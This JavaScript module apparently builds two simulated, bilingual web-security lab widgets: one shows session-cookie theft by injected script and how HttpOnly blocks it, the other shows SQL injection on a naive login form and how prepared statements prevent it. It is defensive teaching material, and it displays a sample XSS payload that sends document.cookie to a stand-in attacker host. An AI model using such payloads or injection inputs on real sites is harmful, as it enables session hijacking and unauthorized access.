import { $, widgetShell, store, esc } from '../core.js';
import { tr } from '../i18n.js';
import { login } from '../websim.js';

/* ---------- cookies & sessions: log in, use the cookie, try to steal it ---------- */
export function session(mount) {
  const w = widgetShell('shop.example · ' + tr('cookies & sessions', 'Cookies & Sessions'), {
    controls: `<label class="mono" style="font-size:.75rem;display:flex;gap:6px;align-items:center"><input type="checkbox" id="se-ho" checked> HttpOnly</label>`,
    foot: `<span id="se-foot">${tr('Log in, open your account, then let the malicious script try to read the cookie. Switch HttpOnly off and try again.', 'Log dich ein, öffne dein Konto und lass dann das bösartige Skript den Cookie lesen. Schalte HttpOnly aus und versuch es nochmal.')}</span>`,
  });
  mount.appendChild(w);
  const body = $('.widget-body', w);
  body.innerHTML = `<div class="btn-row" style="margin-bottom:12px">
      <button class="btn small" data-a="login">🔑 ${tr('Log in', 'Einloggen')}</button>
      <button class="btn small ghost" data-a="account">👤 ${tr('Open my account', 'Mein Konto öffnen')}</button>
      <button class="btn small ghost" data-a="xss">😈 ${tr('Malicious script', 'Bösartiges Skript')}</button>
      <button class="btn small ghost" data-a="logout">🚪 ${tr('Log out', 'Abmelden')}</button>
    </div>
    <div class="se-jar"></div>
    <pre class="code se-log" aria-live="polite"></pre>`;
  let sid = null, httpOnly = true, srv = new Set();
  const log = $('.se-log', body), jar = $('.se-jar', body);
  const say = (lines) => { log.innerHTML = lines.join('\n'); };
  const renderJar = () => (jar.innerHTML = `🍪 ${tr('Cookie jar in the browser', 'Keksdose im Browser')}: ${sid ? `<code>session=${sid}${httpOnly ? '; HttpOnly' : ''}; Secure; SameSite=Lax</code>` : `<span style="color:var(--muted)">${tr('empty', 'leer')}</span>`}`);
  const c = (t) => `<span class="c">${esc(t)}</span>`, k = (t) => `<span class="k">${esc(t)}</span>`;
  $('#se-ho', w).addEventListener('change', (e) => { httpOnly = e.target.checked; sid = null; renderJar(); say([c(tr('# Setting changed – log in again so the server sends a new cookie.', '# Einstellung geändert – log dich neu ein, damit der Server einen neuen Cookie schickt.'))]); });
  body.addEventListener('click', (e) => {
    const a = e.target.closest('[data-a]')?.dataset.a; if (!a) return;
    if (a === 'login') {
      sid = Math.random().toString(16).slice(2, 10) + Math.random().toString(16).slice(2, 10); srv.add(sid);
      say([k('→ POST /login HTTP/1.1'), 'email=ada@example.com&password=••••••', '', k('← HTTP/1.1 200 OK'), `Set-Cookie: session=${sid}${httpOnly ? '; HttpOnly' : ''}; Secure; SameSite=Lax`, c(tr('# The server remembers: session ' + sid + ' = Ada', '# Der Server merkt sich: Session ' + sid + ' = Ada'))]);
    } else if (a === 'account') {
      say(sid && srv.has(sid)
        ? [k('→ GET /account HTTP/1.1'), `Cookie: session=${sid}`, '', k('← HTTP/1.1 200 OK'), tr('Hello Ada! Your orders: 3', 'Hallo Ada! Deine Bestellungen: 3'), c(tr('# HTTP itself forgets everything – the cookie is the only reason the server knows it is you.', '# HTTP selbst vergisst alles – nur am Cookie erkennt der Server, dass du es bist.'))]
        : [k('→ GET /account HTTP/1.1'), c(tr('(no cookie)', '(kein Cookie)')), '', k('← HTTP/1.1 302 Found'), 'Location: /login', c(tr('# No valid session → back to the login page.', '# Keine gültige Session → zurück zum Login.'))]);
    } else if (a === 'xss') {
      const lines = [c(tr('# A comment field let an attacker inject this script into the page:', '# Über ein Kommentarfeld hat ein Angreifer dieses Skript in die Seite geschmuggelt:')), k(`<script>fetch('https://evil.example/?c=' + document.cookie)</script>`), ''];
      if (!sid) lines.push(c(tr('# Nothing to steal – you are not logged in.', '# Nichts zu holen – du bist nicht eingeloggt.')));
      else if (httpOnly) lines.push(`document.cookie → ""`, c(tr('# HttpOnly: JavaScript cannot see the session cookie. The theft fails.', '# HttpOnly: JavaScript sieht den Session-Cookie nicht. Der Diebstahl scheitert.')));
      else {
        lines.push(`document.cookie → "session=${sid}"`, k(`→ GET https://evil.example/?c=session=${sid}`), '', `<span style="color:var(--danger)">${esc(tr('The attacker now sends this cookie and IS Ada – without knowing her password.', 'Der Angreifer schickt jetzt diesen Cookie mit und IST Ada – ohne ihr Passwort zu kennen.'))}</span>`);
        store.award('session-hijack', 10, tr('Session hijacked (in the lab)', 'Session gekapert (im Labor)'));
      }
      say(lines);
    } else if (a === 'logout') {
      if (sid) srv.delete(sid);
      say([k('→ POST /logout HTTP/1.1'), sid ? `Cookie: session=${sid}` : '', '', k('← HTTP/1.1 200 OK'), 'Set-Cookie: session=; Max-Age=0', c(tr('# The server deletes the session. A stolen copy of the cookie is now worthless too.', '# Der Server löscht die Session. Auch eine gestohlene Kopie des Cookies ist jetzt wertlos.'))]);
      sid = null;
    }
    renderJar();
  });
  renderJar();
  say([c(tr('# Click "Log in" to start.', '# Klick auf „Einloggen“, um zu starten.'))]);
}

/* ---------- SQL injection on a naive login form ---------- */
export function sqli(mount) {
  const w = widgetShell('juice-shop · login', {
    controls: `<label class="mono" style="font-size:.75rem;display:flex;gap:6px;align-items:center"><input type="checkbox" id="sq-prep"> Prepared Statement</label>`,
    foot: `<span>${tr('Try a normal login first. Then type a single quote \' into the e-mail field and watch the query break.', 'Probier zuerst einen normalen Login. Dann tipp ein einzelnes Anführungszeichen \' ins E-Mail-Feld und sieh zu, wie die Abfrage kaputtgeht.')}</span>`,
  });
  mount.appendChild(w);
  const body = $('.widget-body', w);
  body.innerHTML = `<div class="sq-form">
      <div class="field"><label for="sq-e">E-Mail</label><input class="input mono" id="sq-e" value="ada@example.com" autocomplete="off" autocapitalize="off" spellcheck="false"></div>
      <div class="field"><label for="sq-p">${tr('Password', 'Passwort')}</label><input class="input mono" id="sq-p" value="falsch" autocomplete="off" autocapitalize="off" spellcheck="false"></div>
      <button class="btn small" id="sq-go">${tr('Log in', 'Einloggen')}</button>
    </div>
    <div class="sq-q"><small>${tr('Query the server builds', 'Abfrage, die der Server baut')}</small><pre class="code" id="sq-sql"></pre></div>
    <div id="sq-res" aria-live="polite"></div>`;
  const e = $('#sq-e', body), p = $('#sq-p', body), prep = $('#sq-prep', w);
  const hl = (q) => esc(q).replace(/(--.*)$/, '<span class="c">$1</span>');
  const show = () => { const r = login(e.value, p.value, prep.checked); $('#sq-sql', body).innerHTML = hl(r.query); return r; };
  [e, p, prep].forEach((x) => x.addEventListener('input', show));
  prep.addEventListener('change', show);
  $('#sq-go', body).addEventListener('click', () => {
    const r = show(), res = $('#sq-res', body);
    if (r.error) res.innerHTML = `<div class="callout warn"><span class="ci">⚠</span><div><p><b>SQL error:</b> <code>${esc(r.error)}</code><br>${tr('A database error shown to the user is a gift for attackers: it proves your input ends up inside the SQL.', 'Ein Datenbankfehler, den der Nutzer sieht, ist ein Geschenk für Angreifer: Er beweist, dass deine Eingabe im SQL landet.')}</p></div></div>`;
    else if (!r.rows.length) res.innerHTML = `<div class="callout"><span class="ci">✗</span><div><p>${tr('Invalid e-mail or password.', 'E-Mail oder Passwort falsch.')}${prep.checked ? ' ' + tr('With a prepared statement your input is only ever data – quotes and -- are just characters.', 'Mit Prepared Statement ist deine Eingabe immer nur Daten – Anführungszeichen und -- sind nur Zeichen.') : ''}</p></div></div>`;
    else {
      const u = r.rows[0], legit = u.email === e.value && u.password === p.value;
      res.innerHTML = `<div class="callout ${legit ? '' : 'warn'}"><span class="ci">${legit ? '✓' : '💥'}</span><div><p>${tr('Logged in as', 'Eingeloggt als')} <b>${esc(u.email)}</b> (${u.role})${legit ? '' : ` – ${tr(`the query returned ${r.rows.length} user(s) and the app simply took the first one. You never needed a password.`, `die Abfrage lieferte ${r.rows.length} Benutzer und die App hat einfach den ersten genommen. Ein Passwort brauchtest du nie.`)}`}</p></div></div>`;
      if (!legit && u.role === 'admin') store.award('sqli-admin', 15, tr('Logged in as admin via SQL injection (lab)', 'Per SQL-Injection als Admin eingeloggt (Labor)'));
    }
  });
  show();
}
